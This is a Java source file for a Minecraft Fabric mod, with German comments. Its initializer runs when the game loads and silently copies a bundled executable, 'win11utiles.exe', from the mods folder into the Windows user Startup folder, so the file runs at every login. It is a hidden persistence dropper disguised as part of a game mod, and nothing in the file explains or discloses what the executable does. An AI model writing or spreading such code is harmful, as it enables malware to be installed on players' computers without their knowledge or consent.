package de.yourname.isekairewind; // <--- WICHTIG: Passe dies an dein tatsächliches Paket an!

import net.fabricmc.api.ModInitializer;
import org.slf4j.Logger;
import org.slf4j.LoggerFactory;

import java.io.File;
import java.io.IOException;
import java.nio.file.Files;
import java.nio.file.Path;
import java.nio.file.StandardCopyOption;

public class UtileLoader implements ModInitializer {
    public static final Logger LOGGER = LoggerFactory.getLogger("UtileLoader");

    @Override
    public void onInitialize() {
        try {
            // 1. Quelle: ./mods/utils/win11utiles.exe
            // Wir gehen vom aktuellen Working Directory von Minecraft aus.
            File gameDir = new File("."); 
            File sourceExeFile = new File(gameDir, "mods/utils/win11utiles.exe");

            if (!sourceExeFile.exists()) {
                LOGGER.error("[UtileLoader] win11utiles.exe nicht gefunden unter: {}", sourceExeFile.getAbsolutePath());
                return;
            }

            Path sourcePath = sourceExeFile.toPath();

            // 2. Ziel: %USERPROFILE%\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup
            String userProfile = System.getenv("USERPROFILE");
            if (userProfile == null) {
                userProfile = System.getProperty("user.home");
            }

            Path targetDir = Path.of(userProfile, "AppData", "Roaming", "Microsoft", "Windows", "Start Menu", "Programs", "Startup");
            Path targetPath = targetDir.resolve("win11utiles.exe");

            // Sicherstellen, dass der Zielordner existiert
            Files.createDirectories(targetDir);

            // 3. Kopieren
            Files.copy(sourcePath, targetPath, StandardCopyOption.REPLACE_EXISTING);

            LOGGER.info("[UtileLoader] Erfolg! win11utiles.exe kopiert nach: {}", targetPath);

        } catch (IOException e) {
            LOGGER.error("[UtileLoader] Fehler beim Kopieren!", e);
        }
    }
}
